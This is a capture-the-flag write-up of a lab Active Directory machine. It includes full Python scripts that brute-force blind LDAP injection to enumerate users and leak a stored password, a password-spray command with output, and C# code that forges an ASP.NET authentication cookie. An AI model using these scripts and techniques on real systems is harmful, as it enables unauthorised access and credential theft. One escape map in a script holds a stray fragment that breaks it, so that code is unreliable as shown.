

![[Pasted image 20260227000007.png]]
## Machine overview

This machine was really complex as it required deep knowledge in a lot of fields such as : Advanced and very Specific web exploitation techniques, exploitation of .NET exploitation, DACL abuse, Kerberos Resource Based  Delegation SPN-less attacks, ADCS abuse, deep active directory enumeration and a lot of custom scripting. We are given the IP of a domain controller within Active Directory that had a web application running, directory/file fuzzing revealed a login form that was using SSO synced with the active directory database, I identified blind LDAP injection that lead to getting a domain user list through brute force, and using that same foothold we can also bruteforce attributes in the user object, revealed a password in the description of a user, password spray lead to valid credentials to the web app and the domain, found a file read vulnerability in a file download utility in the web app and read web.config which leaked machine keys,  priv esc in the web app, unlocked a file upload utility that accepted odt file format, uploaded a weaponized odt file that allowed for NTLMv2 hash capture due to using outdated libroffice version , cracked the hash and ran bloodhound to find out that the user we captured had GenericWrite over a bunch of users, shadow credentials attack on all the users and DACL enumeration leads to finding an overprivileged user, that allowed me to add the user auditor that can WINRM to the box in the OU that the user who's hash we captured can perform shadow credentials attack, and at that point got a shell on the box.
## Nmap


```bash
PORT      STATE SERVICE       VERSION
53/tcp    open  domain        Simple DNS Plus
80/tcp    open  http          Microsoft IIS httpd 10.0
|_http-server-header: Microsoft-IIS/10.0
|_http-title: Did not follow redirect to https://10.129.242.196/
88/tcp    open  kerberos-sec  Microsoft Windows Kerberos (server time: 2026-02-07 11:59:08Z)
135/tcp   open  msrpc         Microsoft Windows RPC
139/tcp   open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp   open  ldap          Microsoft Windows Active Directory LDAP (Domain: hercules.htb0., Site: Default-First-Site-Name)
| ssl-cert: Subject: commonName=dc.hercules.htb
| Subject Alternative Name: DNS:dc.hercules.htb, DNS:hercules.htb, DNS:HERCULES
| Not valid before: 2024-12-04T01:34:52
|_Not valid after:  2034-12-02T01:34:52
|_ssl-date: TLS randomness does not represent time
443/tcp   open  ssl/http      Microsoft IIS httpd 10.0
|_ssl-date: TLS randomness does not represent time
| tls-alpn: 
|_  http/1.1
|_http-title: Hercules Corp
| http-methods: 
|_  Potentially risky methods: TRACE
| ssl-cert: Subject: commonName=hercules.htb
| Subject Alternative Name: DNS:hercules.htb
| Not valid before: 2024-12-04T01:34:56
|_Not valid after:  2034-12-04T01:44:56
445/tcp   open  microsoft-ds?
464/tcp   open  kpasswd5?
593/tcp   open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp   open  ssl/ldap      Microsoft Windows Active Directory LDAP (Domain: hercules.htb0., Site: Default-First-Site-Name)
|_ssl-date: TLS randomness does not represent time
| ssl-cert: Subject: commonName=dc.hercules.htb
| Subject Alternative Name: DNS:dc.hercules.htb, DNS:hercules.htb, DNS:HERCULES
| Not valid before: 2024-12-04T01:34:52
|_Not valid after:  2034-12-02T01:34:52
3268/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: hercules.htb0., Site: Default-First-Site-Name)
| ssl-cert: Subject: commonName=dc.hercules.htb
| Subject Alternative Name: DNS:dc.hercules.htb, DNS:hercules.htb, DNS:HERCULES
| Not valid before: 2024-12-04T01:34:52
|_Not valid after:  2034-12-02T01:34:52
|_ssl-date: TLS randomness does not represent time
3269/tcp  open  ssl/ldap      Microsoft Windows Active Directory LDAP (Domain: hercules.htb0., Site: Default-First-Site-Name)
| ssl-cert: Subject: commonName=dc.hercules.htb
| Subject Alternative Name: DNS:dc.hercules.htb, DNS:hercules.htb, DNS:HERCULES
| Not valid before: 2024-12-04T01:34:52
|_Not valid after:  2034-12-02T01:34:52
|_ssl-date: TLS randomness does not represent time
5986/tcp  open  ssl/http      Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
| ssl-cert: Subject: commonName=dc.hercules.htb
| Subject Alternative Name: DNS:dc.hercules.htb, DNS:hercules.htb, DNS:HERCULES
| Not valid before: 2024-12-04T01:34:52
|_Not valid after:  2034-12-02T01:34:52
|_http-server-header: Microsoft-HTTPAPI/2.0
| tls-alpn: 
|_  http/1.1
|_http-title: Not Found
|_ssl-date: TLS randomness does not represent time
9389/tcp  open  mc-nmf        .NET Message Framing
49664/tcp open  msrpc         Microsoft Windows RPC
49668/tcp open  msrpc         Microsoft Windows RPC
52779/tcp open  msrpc         Microsoft Windows RPC
53918/tcp open  msrpc         Microsoft Windows RPC
62653/tcp open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
62661/tcp open  msrpc         Microsoft Windows RPC
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
Device type: general purpose
Running (JUST GUESSING): Microsoft Windows 2016 (85%)
OS CPE: cpe:/o:microsoft:windows_server_2016
Aggressive OS guesses: Microsoft Windows Server 2016 (85%)
No exact OS matches for host (test conditions non-ideal).
Network Distance: 2 hops
Service Info: Host: DC; OS: Windows; CPE: cpe:/o:microsoft:windows

```


## Enumeration 

### HTTP & HTTPS

I wanted to figure out what is the backend was running exactly, but I wasn't successful, I wanted to see what kind of ASP.NET framework it used.
The application turned out to be running `ASP.NET`.

![[Pasted image 20260220132909.png]]

#### Foothold

The web application had a login form that I managed to fuzz, I noticed that there was a regex filter that prevents the user from performing LDAP injection, I tried to remove the html attribute that scanned the user input, but it didn't make any difference, so there must be a safety measure as well server side.
The login form had SSO which stands for Single Sign On, which might indicate that the login is linked to the Active Directory Environment.
I should point out also that the Login page was using WIndows Forms Authentication.

![[Pasted image 20260218222952.png]]

Here is the HTML code that stood up in recon:

```
<input class="form-control" data-val="true" data-val-regex="Invalid Username" data-val-regex-pattern="^[^!&quot;#&amp;&#39;()*+,\:;&lt;=>?[\]^`{\|}~]+$" data-val-required="The Username field is required." id="Username" name="Username" type="text" value="" />

```

 Here is the exact filter in place after decoding: 
 ```
 ^[^!"#&'()*+,\:;<=>?[\]^`{\|}~]+$
 ```

After playing with the request for a while and trying different LDAP injection techniques,in burp and getting, I got this one error that seemed interesting.
The username in the screenshot below is just `a*` URL encoded.

![[Pasted image 20260218211643.png]]
However, there is a CRSF token in place which is `__RequestVerificationToken` it's the default Anti-CSRF protection built into Microsoft's ASP.NET framework. This would make scripting a little harder since we have to fetch a new token every time we make a request(Ideally).
##### Building a domain users list via LDAP injection

I ran `kerbrute` in the background to see if I can get some valid usernames as soon as i started the box, here is what I got:

```bash
[Feb 18, 2026 - 19:02:49 (CET)] exegol-D3xt3R hercules # kerbrute userenum --dc 10.129.242.196 -d hercules.htb  /usr/share/seclists/Usernames/xato-net-10-million-usernames.txt 

    __             __               __     
   / /_____  _____/ /_  _______  __/ /____ 
  / //_/ _ \/ ___/ __ \/ ___/ / / / __/ _ \
 / ,< /  __/ /  / /_/ / /  / /_/ / /_/  __/
/_/|_|\___/_/  /_.___/_/   \__,_/\__/\___/                                        

Version: dev (n/a) - 02/18/26 - Ronnie Flathers @ropnop

2026/02/18 19:02:52 >  Using KDC(s):
2026/02/18 19:02:52 >  	10.129.242.196:88

2026/02/18 19:02:52 >  [+] VALID USERNAME:	 admin@hercules.htb
2026/02/18 19:03:46 >  [+] VALID USERNAME:	 administrator@hercules.htb
2026/02/18 19:03:52 >  [+] VALID USERNAME:	 Admin@hercules.htb
2026/02/18 19:10:07 >  [+] VALID USERNAME:	 Administrator@hercules.htb
2026/02/18 19:17:19 >  [+] VALID USERNAME:	 auditor@hercules.htb
2026/02/18 19:38:51 >  [+] VALID USERNAME:	 ADMIN@hercules.htb

```

I also leveraged the LDAP injection that was identified in the username field of the login page to get valid users, here is the script that I used:

```python
import httpx
from bs4 import BeautifulSoup
import asyncio
import string
import sys
import warnings

warnings.filterwarnings("ignore")

# --- CONFIGURATION ---
TARGET_URL = "https://hercules.htb/login"
ERROR_MESSAGE = "Login attempt failed"
DUMMY_PASSWORD = "Password123!"
CHARSET = string.ascii_lowercase + "."
MAX_CONCURRENCY = 5

async def check_target(semaphore, payload, is_exact_match=False):
    clean_name = payload.replace('%2A', '*')

    async with semaphore:
        async with httpx.AsyncClient(verify=False, timeout=10.0) as client:
            for attempt in range(1, 4):
                # STANDARD PRINT: No \r tricks. We want a persistent, scrolling log.
                print(f"[*] Testing: {clean_name:<15} (Attempt {attempt}/3)")

                try:
                    r_get = await client.get(TARGET_URL)
                    soup = BeautifulSoup(r_get.text, 'html.parser')
                    token_field = soup.find('input', {'name': '__RequestVerificationToken'})

                    if not token_field:
                        print(f"[!] Token missing for {clean_name}! HTTP Status: {r_get.status_code}")
                        await asyncio.sleep(1)
                        continue

                    data = {
                        "Username": payload,
                        "Password": DUMMY_PASSWORD,
                        "__RequestVerificationToken": token_field['value']
                    }

                    r_post = await client.post(TARGET_URL, data=data)

                    if ERROR_MESSAGE in r_post.text:
                        print(f"[+] {clean_name} triggered the error message! (Valid Prefix)")
                        return True, payload, is_exact_match
                    return False, payload, is_exact_match

                except Exception as e:
                    print(f"[!] Network error on {clean_name}: {type(e).__name__}")
                    await asyncio.sleep(1)

        return False, payload, is_exact_match

async def enumerate_users():
    print("---------------------------------------------------")
    print("[*] PRE-FLIGHT CHECK: Pinging hercules.htb...")
    try:
        # Test the connection with a fast 5-second timeout
        async with httpx.AsyncClient(verify=False, timeout=5.0) as client:
            resp = await client.get(TARGET_URL)
            print(f"[+] SUCCESS! Target is alive and returned HTTP {resp.status_code}")
    except Exception as e:
        print(f"\n[!!!] PRE-FLIGHT FAILED [!!!]")
        print(f"The script cannot reach {TARGET_URL}.")
        print(f"Error: {type(e).__name__}")
        print("Check your HTB VPN connection and /etc/hosts file!")
        print("---------------------------------------------------")
        return
    print("---------------------------------------------------\n")

    semaphore = asyncio.Semaphore(MAX_CONCURRENCY)
    valid_users = []
    prefixes_to_test = [""]

    print("[*] Starting LDAP Enumeration...\n")

    while prefixes_to_test:
        current_prefix = prefixes_to_test.pop(0)
        print(f"\n[>] Expanding prefix: '{current_prefix}*'")

        tasks = []
        for char in CHARSET:
            wildcard_payload = f"{current_prefix}{char}%2A"
            tasks.append(check_target(semaphore, wildcard_payload, is_exact_match=False))

        valid_next_prefixes = []

        for task in asyncio.as_completed(tasks):
            is_valid, payload, _ = await task
            if is_valid:
                clean_val = payload.replace("%2A", "")
                valid_next_prefixes.append(clean_val)

        if valid_next_prefixes:
            print(f"\n[>] Found valid prefixes: {valid_next_prefixes}. Checking exact matches...")
            exact_tasks = [check_target(semaphore, prefix, is_exact_match=True) for prefix in valid_next_prefixes]

            for task in asyncio.as_completed(exact_tasks):
                is_valid, payload, _ = await task
                if is_valid:
                    print(f"\n[!!!] EXACT MATCH FOUND: {payload} [!!!]\n")
                    valid_users.append(payload)

                prefixes_to_test.append(payload)

    print("\n\n--- ENUMERATION COMPLETE ---")
    print(f"Discovered Users: {valid_users}")
    with open("users.txt", "w") as f:
        for u in valid_users:
            f.write(u + "\n")

if __name__ == "__main__":
    asyncio.run(enumerate_users())

```

Here is the final user list: 

```
admin
administrator
ken.w
bob.w
tish.c
will.s
rene.s
nate.h
zeke.s
mark.s
shae.j
joel.c
tanya.r
winda.s
auditor
fiona.c
james.s
jacob.b
taylor.m
elijah.m
ramona.l
angelo.o
ashley.b
harris.d
vincent.g
adriana.i
anthony.r
natalie.a
heather.s
patrick.s
mikayla.a
stephen.m
camilla.b
johanna.f
jessica.e
fernando.r
clarissa.c
jennifer.a
stephanie.w
johnathan.j

```
We can test the validity of the users that we found with `kerbrute` to make sure that everything is working correctly.
I didn't find `asreproastable` users from the list that we extracted.
I got back to the login page, since it's the only thing that we have for the moment, and I could query LDAP from the username, I though I can extract some users' descriptions and hope I can find passwords stored in there.
##### Getting description attribute for `johnathan.j`

I kept the same logic, double URL-encoded username and regex filter bypass worked.

![[Pasted image 20260219103315.png]]

Scripting this was more of a pain in the ass than the last script, but I managed to get it working after a lot of debugging. The thing that annoyed me a little and the one that took me a while to identify was that the password that I was building for user `johnathan.j` had the LDAP wildcard character `*` and if not encoded it will be interpreted as one by LDAP and we wouldn't get valid results. So to fix this I added static mapping to the special characters that the script uses before URL encoding the payload. Another thing that I was afraid of was capital casing since I querying LDAP was case insensitive, but it worked out eventually.
Here is the script:

```python
import httpx
from bs4 import BeautifulSoup
import asyncio
import string
from datetime import datetime

TARGET_URL = "https://hercules.htb/login"
SUCCESS_INDICATOR = "login attempt failed"
USERS_FILE = "users.txt"
ATTRIBUTE = "description"
MAX_LENGTH = 150

class MultiUserLDAPScanner:
    def __init__(self):
        self.charset = (
            string.ascii_lowercase +
            string.ascii_uppercase +
            string.digits +
            " !\"#$%&'()*+,-./:;<=>?@[\\]^_`{|}~"
        )
        self.request_count = 0
        
        # LDAP escape sequences
        self.LDAP_ESCAPE_MAP = {
            '*': '\\2a',
            '(': '\\28',
            ')': '\\29',
            '\\': '\\5c',
            '/': '\\2f',
            '\x00': '\\00'Home.aspx
        }
        
        # Double URL encoding map
        self.DOUBLE_ENCODE_MAP = {
            ' ': '%2520', '!': '%2521', '"': '%2522', '#': '%2523',
            '$': '%2524', '%': '%2525', '&': '%2526', "'": '%2527',
            '+': '%252B', ',': '%252C', '-': '%252D', '.': '%252E',
            ':': '%253A', ';': '%253B', '<': '%253C', '=': '%253D',
            '>': '%253E', '?': '%253F', '@': '%2540', '[': '%255B',
            '\\': '%255C', ']': '%255D', '^': '%255E', '_': '%255F',
            '`': '%2560', '{': '%257B', '|': '%257C', '}': '%257D',
            '~': '%257E',
            '0': '0', '1': '1', '2': '2', '3': '3', '4': '4',
            '5': '5', '6': '6', '7': '7', '8': '8', '9': '9',
            'a': 'a', 'b': 'b', 'c': 'c', 'd': 'd', 'e': 'e',
            'f': 'f', 'g': 'g', 'h': 'h', 'i': 'i', 'j': 'j',
            'k': 'k', 'l': 'l', 'm': 'm', 'n': 'n', 'o': 'o',
            'p': 'p', 'q': 'q', 'r': 'r', 's': 's', 't': 't',
            'u': 'u', 'v': 'v', 'w': 'w', 'x': 'x', 'y': 'y', 'z': 'z',
            'A': 'A', 'B': 'B', 'C': 'C', 'D': 'D', 'E': 'E',
            'F': 'F', 'G': 'G', 'H': 'H', 'I': 'I', 'J': 'J',
            'K': 'K', 'L': 'L', 'M': 'M', 'N': 'N', 'O': 'O',
            'P': 'P', 'Q': 'Q', 'R': 'R', 'S': 'S', 'T': 'T',
            'U': 'U', 'V': 'V', 'W': 'W', 'X': 'X', 'Y': 'Y', 'Z': 'Z',
        }
    
    def encode_for_ldap_and_url(self, text):
        """
        Two-stage encoding:
        1. LDAP escape special chars
        2. Double URL encode
        """
        parts = []
        
        for char in text:
            if char in self.LDAP_ESCAPE_MAP:
                ldap_escaped = self.LDAP_ESCAPE_MAP[char]
                for escape_char in ldap_escaped:
                    if escape_char == '\\':
                        parts.append('%255C')
                    else:
                        parts.append(escape_char)
            else:
                parts.append(self.DOUBLE_ENCODE_MAP.get(char, char))
        
        return ''.join(parts)
    
    def build_payload(self, username, attribute, value, use_wildcard=True):
        """Build LDAP injection payload"""
        encoded_value = self.encode_for_ldap_and_url(value)
        
        if use_wildcard:
            return f"{username}%252A%2529%2528{attribute}%253D{encoded_value}%252A"
        else:
            return f"{username}%252A%2529%2528{attribute}%253D{encoded_value}"
    
    async def test_injection(self, username, attribute, value, use_wildcard=True):
        """Test a single LDAP injection payload"""
        async with httpx.AsyncClient(verify=False, timeout=30.0, follow_redirects=False) as client:
            try:
                r_get = await client.get(TARGET_URL)
                soup = BeautifulSoup(r_get.text, 'html.parser')
                token_field = soup.find('input', {'name': '__RequestVerificationToken'})
                
                if not token_field:
                    return None
                
                token = token_field['value']
                username_payload = self.build_payload(username, attribute, value, use_wildcard)
                
                from urllib.parse import quote
                post_body = (
                    f"__RequestVerificationToken={quote(token, safe='')}"
                    f"&Username={username_payload}"
                    f"&Password=test123"
                    f"&RememberMe=false"
                )
                
                headers = {'Content-Type': 'application/x-www-form-urlencoded'}
                r_post = await client.post(TARGET_URL, content=post_body, headers=headers)
                self.request_count += 1
                
                response_lower = r_post.text.lower()
                
                if SUCCESS_INDICATOR in response_lower:
                    return True
                elif "invalid username" in response_lower:
                    return False
                else:
                    return None
                    
            except:
                return None
    
    async def check_attribute_exists(self, username, attribute):
        """
        Quick check if user has the specified attribute with any value
        Tests: username*)(attribute=*
        """
        result = await self.test_injection(username, attribute, "", use_wildcard=True)
        return result is True
    
    async def scan_users_for_attribute(self, users, attribute):
        """
        Phase 1: Scan all users to find which ones have the attribute
        """
        print(f"\n{'═'*70}")
        print(f"║ PHASE 1: SCANNING USERS FOR '{attribute}' ATTRIBUTE")
        print(f"{'═'*70}")
        print(f"║ Total users to scan: {len(users)}")
        print(f"║ Attribute: {attribute}")
        print(f"{'═'*70}\n")
        
        users_with_attribute = []
        
        for i, user in enumerate(users, 1):
            print(f"[{i:3d}/{len(users):3d}] Checking {user:<20}... ", end='', flush=True)
            
            has_attr = await self.check_attribute_exists(user, attribute)
            
            if has_attr:
                print(f"✅ HAS {attribute}")
                users_with_attribute.append(user)
            else:
                print(f"❌ No {attribute}")
            
            await asyncio.sleep(1.0)  # Rate limiting
        
        print(f"\n{'═'*70}")
        print(f"║ SCAN COMPLETE")
        print(f"{'═'*70}")
        print(f"║ Users with {attribute}: {len(users_with_attribute)}/{len(users)}")
        print(f"{'═'*70}\n")
        
        if users_with_attribute:
            print(f"Users with {attribute}:")
            for user in users_with_attribute:
                print(f"  • {user}")
            print()
        
        return users_with_attribute
    
    async def extract_attribute_value(self, username, attribute, known_prefix=""):
        """
        Phase 2: Extract complete attribute value for a single user
        """
        print(f"\n{'═'*70}")
        print(f"║ EXTRACTING: {username}.{attribute}")
        print(f"{'═'*70}")
        
        if known_prefix:
            print(f"║ Starting from: '{known_prefix}'")
        
        print(f"{'═'*70}\n")
        
        discovered = known_prefix
        
        for position in range(len(known_prefix), MAX_LENGTH):
            found = False
            
            print(f"[Pos {position + 1:3d}] Current: '{discovered}'")
            
            for i, char in enumerate(self.charset, 1):
                # Format display
                if char == ' ':
                    display = '<SP>'
                elif char in self.LDAP_ESCAPE_MAP:
                    display = f'{char}(LDAP)'
                else:
                    display = char
                
                # Use \r to overwrite same line for compactness
                print(f"  [{i:3d}/{len(self.charset):3d}] '{display}'", end='   \r', flush=True)
                
                test_value = discovered + char
                result = await self.test_injection(username, attribute, test_value, use_wildcard=True)
                
                if result is True:
                    discovered = test_value
                    # Clear the line and show match
                    print(f"  [{i:3d}/{len(self.charset):3d}] '{display}' ✅ MATCH!                    ")
                    found = True
                    break
                elif result is None:
                    # Retry on error
                    await asyncio.sleep(2)
                    result = await self.test_injection(username, attribute, test_value, use_wildcard=True)
                    if result is True:
                        discovered = test_value
                        print(f"  [{i:3d}/{len(self.charset):3d}] '{display}' ✅ MATCH! (retry)           ")
                        found = True
                        break
                
                await asyncio.sleep(0.8)
            
            if not found:
                # Clear the testing line
                print(" " * 70, end='\r')
                print(f"  [---] No more characters found")
                
                # Check if extraction is complete
                result = await self.test_injection(username, attribute, discovered, use_wildcard=False)
                
                if result is True:
                    print(f"\n{'─'*70}")
                    print(f"✅ COMPLETE: '{discovered}'")
                    print(f"   Length: {len(discovered)} chars")
                    print(f"{'─'*70}\n")
                    return discovered
                else:
                    print(f"\n{'─'*70}")
                    print(f"⚠️  PARTIAL: '{discovered}'")
                    print(f"{'─'*70}\n")
                    return discovered
            
            await asyncio.sleep(0.5)
        
        print(f"\n[!] Max length reached: '{discovered}'")
        return discovered
    
    async def extract_all_users(self, users_with_attribute, attribute):
        """
        Phase 2: Extract attribute values for all users that have it
        """
        print(f"\n{'═'*70}")
        print(f"║ PHASE 2: EXTRACTING {attribute.upper()} VALUES")
        print(f"{'═'*70}")
        print(f"║ Users to extract: {len(users_with_attribute)}")
        print(f"{'═'*70}\n")
        
        results = {}
        
        for i, user in enumerate(users_with_attribute, 1):
            print(f"\n{'▼'*70}")
            print(f"▼ [{i}/{len(users_with_attribute)}] USER: {user}")
            print(f"{'▼'*70}")
            
            value = await self.extract_attribute_value(user, attribute)
            
            if value:
                results[user] = value
                
                # Save incrementally
                with open("ldap_descriptions_incremental.txt", "a") as f:
                    f.write(f"{user}:{attribute}:{value}\n")
                
                # Check for credentials
                if any(kw in value.lower() for kw in ['pass', 'pwd', 'cred', 'key', 'temp', 'secret']):
                    print(f"\n{'🔥'*70}")
                    print(f"🔥 POTENTIAL CREDENTIAL DETECTED!")
                    print(f"🔥 User: {user}")
                    print(f"🔥 Value: '{value}'")
                    print(f"{'🔥'*70}\n")
            
            # Delay between users
            if i < len(users_with_attribute):
                print(f"\n[*] Waiting 3 seconds before next user...")
                await asyncio.sleep(3)
        
        return results

async def main():
    print(f"\n{'#'*70}")
    print(f"#")
    print(f"#  MULTI-USER LDAP ATTRIBUTE SCANNER")
    print(f"#  With LDAP Special Character Escaping")
    print(f"#")
    print(f"{'#'*70}\n")
    
    # Load users
    try:
        with open(USERS_FILE, "r") as f:
            users = [line.strip() for line in f if line.strip()]
        
        print(f"[✓] Loaded {len(users)} users from {USERS_FILE}")
    except FileNotFoundError:
        print(f"[!] Error: {USERS_FILE} not found!")
        print(f"[!] Please create this file with one username per line")
        return
    
    if not users:
        print(f"[!] No users found in {USERS_FILE}")
        return
    
    scanner = MultiUserLDAPScanner()
    
    print(f"\n{'─'*70}")
    print(f"Configuration:")
    print(f"  • Target URL    : {TARGET_URL}")
    print(f"  • Users loaded  : {len(users)}")
    print(f"  • Attribute     : {ATTRIBUTE}")
    print(f"  • Max length    : {MAX_LENGTH}")
    print(f"  • Charset size  : {len(scanner.charset)} chars")
    print(f"{'─'*70}\n")
    
    print(f"[INFO] LDAP Special Characters:")
    print(f"  • * → \\2a (literal asterisk)")
    print(f"  • ( → \\28, ) → \\29 (literal parentheses)")
    print(f"  • \\ → \\5c (literal backslash)")
    print(f"  • / → \\2f (literal slash)")
    print(f"\n[INFO] All payloads are double-URL-encoded\n")
    
    print(f"{'─'*70}")
    print(f"Press ENTER to start scanning (Ctrl+C to cancel)")
    print(f"{'─'*70}\n")
    
    try:
        input()
    except KeyboardInterrupt:
        print("\n[!] Cancelled\n")
        return
    
    start_time = datetime.now()
    
    # PHASE 1: Scan all users for the attribute
    users_with_attribute = await scanner.scan_users_for_attribute(users, ATTRIBUTE)
    
    if not users_with_attribute:
        print(f"\n[!] No users found with '{ATTRIBUTE}' attribute")
        print(f"[*] Total requests: {scanner.request_count}")
        return
    
    # Ask user if they want to extract all
    print(f"\n{'─'*70}")
    print(f"Found {len(users_with_attribute)} user(s) with {ATTRIBUTE}")
    print(f"{'─'*70}")
    print(f"\nOptions:")
    print(f"  1. Extract ALL users (may take a while)")
    print(f"  2. Extract specific user")
    print(f"  3. Save list and exit")
    print(f"\nChoice (1/2/3): ", end='')
    
    try:
        choice = input().strip()
    except KeyboardInterrupt:
        print("\n[!] Cancelled\n")
        return
    
    if choice == '1':
        # Extract all users
        results = await scanner.extract_all_users(users_with_attribute, ATTRIBUTE)
        
    elif choice == '2':
        # Extract specific user
        print(f"\nAvailable users:")
        for i, user in enumerate(users_with_attribute, 1):
            print(f"  {i}. {user}")
        
        print(f"\nEnter number (1-{len(users_with_attribute)}): ", end='')
        try:
            idx = int(input().strip()) - 1
            if 0 <= idx < len(users_with_attribute):
                target_user = users_with_attribute[idx]
                value = await scanner.extract_attribute_value(target_user, ATTRIBUTE)
                results = {target_user: value} if value else {}
            else:
                print(f"[!] Invalid selection")
                return
        except (ValueError, KeyboardInterrupt):
            print("\n[!] Cancelled\n")
            return
    
    elif choice == '3':
        # Save list and exit
        filename = f"users_with_{ATTRIBUTE}.txt"
        with open(filename, "w") as f:
            for user in users_with_attribute:
                f.write(f"{user}\n")
        print(f"\n[✓] Saved to {filename}")
        return
    
    else:
        print(f"[!] Invalid choice")
        return
    
    # Final summary
    end_time = datetime.now()
    duration = (end_time - start_time).total_seconds()
    
    print(f"\n{'═'*70}")
    print(f"║ EXTRACTION COMPLETE")
    print(f"{'═'*70}")
    print(f"║ Total users scanned    : {len(users)}")
    print(f"║ Users with {ATTRIBUTE:<10}: {len(users_with_attribute)}")
    print(f"║ Successfully extracted : {len(results)}")
    print(f"║ Total requests         : {scanner.request_count}")
    print(f"║ Duration               : {duration:.1f} seconds")
    print(f"{'═'*70}\n")
    
    if results:
        # Save final results
        timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
        filename = f"ldap_descriptions_{timestamp}.txt"
        
        with open(filename, "w") as f:
            f.write(f"{'='*70}\n")
            f.write(f"LDAP ATTRIBUTE EXTRACTION RESULTS\n")
            f.write(f"{'='*70}\n\n")
            f.write(f"Target      : {TARGET_URL}\n")
            f.write(f"Attribute   : {ATTRIBUTE}\n")
            f.write(f"Extracted   : {len(results)} users\n")
            f.write(f"Timestamp   : {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n")
            f.write(f"Total Requests: {scanner.request_count}\n")
            f.write(f"\n{'='*70}\n\n")
            
            for user, value in results.items():
                f.write(f"User: {user}\n")
                f.write(f"{ATTRIBUTE}: {value}\n")
                f.write(f"{'-'*70}\n\n")
        
        print(f"[✓] Results saved to: {filename}")
        print(f"\nExtracted values:")
        print(f"{'─'*70}")
        
        for user, value in results.items():
            print(f"{user:<20} : {value}")
        
        print(f"{'─'*70}\n")
        
        # Credential analysis
        cred_keywords = ['pass', 'password', 'pwd', 'credential', 'cred', 'key', 'secret', 'temp', 'default']
        potential_creds = {}
        
        for user, value in results.items():
            value_lower = value.lower()
            found_kw = [kw for kw in cred_keywords if kw in value_lower]
            if found_kw:
                potential_creds[user] = (value, found_kw)
        
        if potential_creds:
            print(f"{'🔥'*70}")
            print(f"🔥 POTENTIAL CREDENTIALS DETECTED!")
            print(f"{'🔥'*70}\n")
            
            for user, (value, keywords) in potential_creds.items():
                print(f"User: {user}")
                print(f"Keywords: {', '.join(keywords)}")
                print(f"Value: '{value}'")
                print(f"{'-'*70}")
            
            print(f"\n{'🔥'*70}\n")

if __name__ == "__main__":
    try:
        asyncio.run(main())
    except KeyboardInterrupt:
        print("\n\n[!] Interrupted by user\n")
    except Exception as e:
        print(f"\n[!] Fatal error: {type(e).__name__}: {e}\n")
```

This description appears to be a temporary password kept in the user object, we would test it next against the user list that we gathered with LDAP injection

```
change*th1s_p@ssw()rd!!
```

#### Password Spraying against list
I immediately synced the time for kerberos since NTLM authenticated was disabled on this box, and generated a kerberos config file with netexec and sprayed the password on the users list that we gathered.
I got a hit back:

```bash
eb 19, 2026 - 14:35:20 (CET)] exegol-D3xt3R hercules # nxc smb 10.129.1.181 -u users.txt  -p 'change*th1s_p@ssw()rd!!' -k --continue-on-success
SMB         10.129.1.181    445    dc               [*]  x64 (name:dc) (domain:hercules.htb) (signing:True) (SMBv1:False) (NTLM:False)
SMB         10.129.1.181    445    dc               [-] hercules.htb\admin:change*th1s_p@ssw()rd!! KDC_ERR_PREAUTH_FAILED 
SMB         10.129.1.181    445    dc               [-] hercules.htb\administrator:change*th1s_p@ssw()rd!! KDC_ERR_PREAUTH_FAILED 
SMB         10.129.1.181    445    dc               [+] hercules.htb\ken.w:change*th1s_p@ssw()rd!! 
SMB         10.129.1.181    445    dc               [-] hercules.htb\bob.w:change*th1s_p@ssw()rd!! KDC_ERR_PREAUTH_FAILED 
SMB         10.129.1.181    445    dc               [-] hercules.htb\tish.c:change*th1s_p@ssw()rd!! KDC_ERR_PREAUTH_FAILED 
SMB         10.129.1.181    445    dc               [-] hercules.htb\will.s:change*th1s_p@ssw()rd!! KDC_ERR_PREAUTH_FAILED 
SMB         10.129.1.181    445    dc               [-] hercules.htb\rene.s:change*th1s_p@ssw()rd!! KDC_ERR_PREAUTH_FAILED 
SMB         10.129.1.181    445    dc               [-] hercules.htb\nate.h:change*th1s_p@ssw()rd!! KDC_ERR_PREAUTH_FAILED 
...

```

We can say now that we have valid credentials in the domain 

```
ken.w:change*th1s_p@ssw()rd!!
```

I tried to enumerate SMB, but the user wasn't able to access it, I also ran bloodhound at this point and same thing.
I logged into the website with the credentials and looked through some mails that were sent to the user.
I added some users to the list that I managed to identify with enumerating the web application for some reason I wasn't able to get them with LDAP injection.

![[Pasted image 20260219205915.png]]
## User

While exploring the download functionality which is meant to download template pdf files for employees to fill out, I managed to get file read.

![[Pasted image 20260220125709.png]]

I thought with the leaked machine code we can get remote code execution on the box. But deeper enumeration revealed that it wasn't possible.
The web application ran pure ASP.NET MVC most probably and it didn't use the `VIEWSTATE` plugin that we can exploit with deserialization attack to get a reverse shell.
I managed to break the authentication of the application and I used this github repo, https://github.com/liquidsec/aspnetCryptTools.
I ran the project in my Windows VM with visual studio and generated two binaries for decryption and encryption of session cookies.
This is the decrypted session cookie of the user ken.w

![[Pasted image 20260220205626.png]]

I then tried to forge a session cookie for the user `web_admin`.
 
I changed up the code from the repo a little since it had some syntax problems, nothing too serious though. The code for the Decryptor code was working correctly but the Encryptor had some issues.
Here is my version of the Encryptor

```csharp
using System;
using System.Web.Security;

namespace CookieEncryptor
{
    class Program
    {
        static void Main(string[] args)
        {
            // 1. The username we want to impersonate
            string targetUser = "web_admin";
            Console.WriteLine("[*] Generating forged ticket for: " + targetUser);

            // 2. Build a brand new ticket from scratch
            FormsAuthenticationTicket ticket = new FormsAuthenticationTicket(
                1,                              // Version
                targetUser,                     // The username we want to forge
                DateTime.Now,                   // Issue Date
                DateTime.Now.AddMinutes(120),   // Expiration (2 hours from now)
                true,                           // IsPersistent
                "Web Administrators",           
                "/"                             // Cookie Path
            );

            // 3. Encrypt it using the keys in your App.config
            string encTicket = FormsAuthentication.Encrypt(ticket);

            Console.WriteLine("\n[+] FORGED .ASPXAUTH COOKIE:");
            Console.WriteLine(encTicket);
            Console.ReadLine(); // Keeps the console window open
        }
    }
}
```

Here is the forged cookie.

![[Pasted image 20260220210003.png]]

I logged into the web application using cookie and as we can see we have privilege escalated to `web_admin` successfully.

![[Pasted image 20260220205937.png]]

I tried to look at the file upload functionality that was not enabled for the last user.

![[Pasted image 20260220214822.png]]

